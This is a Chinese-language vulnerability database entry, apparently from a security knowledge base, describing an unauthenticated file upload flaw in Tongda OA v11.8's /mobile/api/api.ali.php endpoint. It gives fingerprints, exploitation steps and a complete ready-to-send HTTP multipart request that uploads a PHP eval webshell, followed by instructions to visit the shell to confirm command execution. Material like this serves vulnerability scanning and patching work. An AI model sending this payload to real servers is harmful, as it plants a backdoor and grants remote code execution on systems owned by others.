---
title: 通达OA v11.8 api.ali.php 任意文件上传
severity: critical
product: tongda-oa
versions: V11.8
ports: 80
keywords: TONGDA-API-ALI-UPLOAD, rce, file_upload, 无需认证, 国产, oa, 通达OA, Office Anywhere, api.ali.php, tongda-oa
entry: 构造 multipart 请求，向 /mobile/api/api.ali.php 上传 PHP webshell
verified: false
sources: WgpSec AboutSecurity · Vuln/web/tongda-oa/TONGDA-API-ALI-UPLOAD.md
---

## 指纹

- 通达OA
- Office Anywhere
- api.ali.php

## 漏洞描述

通达OA v11.8 api.ali.php 接口存在未授权文件上传漏洞，可直接上传 PHP webshell。

## 影响版本

- V11.8

## 前置条件

- 无需认证
- 目标为通达OA V11.8，`/mobile/api/api.ali.php` 接口可访问

## 利用步骤

1. 构造 multipart 请求，向 `/mobile/api/api.ali.php` 上传 PHP webshell
2. 根据返回的文件路径，访问 webshell 确认命令执行

## Payload

```http
POST /mobile/api/api.ali.php HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary

------WebKitFormBoundary
Content-Disposition: form-data; name="file"; filename="test.php"
Content-Type: application/octet-stream

<?php @eval($_POST['cmd']);?>
------WebKitFormBoundary--
```

## 验证方法

上传后访问 webshell 路径确认执行。

## 参考

- 上游条目：WgpSec AboutSecurity `Vuln/web/tongda-oa/TONGDA-API-ALI-UPLOAD.md`
